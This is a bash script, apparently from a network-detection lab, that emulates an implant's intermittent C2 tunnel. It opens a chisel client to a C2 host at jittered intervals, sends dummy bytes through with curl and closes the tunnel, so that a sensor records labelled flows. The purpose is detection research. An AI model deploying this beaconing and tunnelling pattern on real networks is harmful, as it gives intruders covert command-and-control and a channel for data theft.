#!/usr/bin/env bash
# Runs ON the attacker (client) VM. Emulates an intermittent C2 tunnel
# (ATT&CK T1571/T1572/T1095): instead of one always-on tunnel, the implant
# "checks in" on an interval — each check-in brings a chisel tunnel up, moves a
# little data through it, and tears it down. Deployed + invoked by
# scripts/run_tunneling.sh.
#
# Why check-ins and not one long tunnel: real implants reconnect periodically,
# and each check-in is a separate connection, so the sensor records one labeled
# tunnel flow per check-in (dozens per host per episode) instead of a single
# flow. The discriminative signal stays the tunnel's service<->port mismatch and
# its byte/timing shape, not merely "periodic small packets".
#
# Usage: tunnel.sh <c2_ip> <tunnel_port> <inner_port> <duration_s>
# Env (reality-gap knobs):
#   CHECK_IN_INTERVAL_S   seconds between check-ins (default 30)
#   JITTER_PCT            +/- randomization on the interval (default 20)
#   PAYLOAD_BYTES         bytes per request through the tunnel (default 512)
#   REQUESTS_PER_CHECKIN  requests moved per check-in (default 3)

set -uo pipefail

C2_IP="${1:?c2_ip}"
TUNNEL_PORT="${2:?tunnel_port}"
INNER_PORT="${3:?inner_port}"
DURATION="${4:?duration_s}"

CHECK_IN_INTERVAL_S="${CHECK_IN_INTERVAL_S:-30}"
JITTER_PCT="${JITTER_PCT:-20}"
PAYLOAD_BYTES="${PAYLOAD_BYTES:-512}"
REQUESTS_PER_CHECKIN="${REQUESTS_PER_CHECKIN:-3}"

LOCAL_PORT=19000
CHISEL_LOG=/tmp/attack_chisel.log
PAYLOAD="$(head -c "$PAYLOAD_BYTES" /dev/zero | tr '\0' 'x')"

jittered_sleep() {   # sleep CHECK_IN_INTERVAL_S +/- JITTER_PCT, bounded by remaining time
    local remaining="$1"
    local secs
    secs="$(python3 -c "import random,sys;i=float('${CHECK_IN_INTERVAL_S}');j=float('${JITTER_PCT}')/100.0;r=float('${remaining}');print(max(0.0,min(i*(1+random.uniform(-j,j)),r)))")"
    sleep "$secs"
}

end=$(( $(date +%s) + DURATION ))
checkin=0

while [[ $(date +%s) -lt $end ]]; do
    checkin=$((checkin + 1))

    # Bring the tunnel up: localhost:LOCAL_PORT -> (through c2) -> 127.0.0.1:INNER_PORT
    nohup chisel client "${C2_IP}:${TUNNEL_PORT}" \
        "${LOCAL_PORT}:127.0.0.1:${INNER_PORT}" >>"$CHISEL_LOG" 2>&1 &
    cpid=$!

    # Wait for the local forwarder (up to ~5s).
    up=false
    for _ in $(seq 1 10); do
        if curl -s -o /dev/null "http://127.0.0.1:${LOCAL_PORT}/hello"; then up=true; break; fi
        sleep 0.5
    done

    # Move a little data through the tunnel.
    if $up; then
        for _ in $(seq 1 "$REQUESTS_PER_CHECKIN"); do
            curl -s -o /dev/null --data "$PAYLOAD" \
                -H "Content-Type: application/octet-stream" \
                "http://127.0.0.1:${LOCAL_PORT}/submit" || true
        done
    fi

    # Tear the tunnel down so this check-in is a distinct, closed flow.
    kill "$cpid" 2>/dev/null || true
    wait "$cpid" 2>/dev/null || true

    remaining=$(( end - $(date +%s) ))
    [[ $remaining -le 0 ]] && break
    jittered_sleep "$remaining"
done

pkill -x chisel 2>/dev/null || true
echo "completed ${checkin} check-ins"
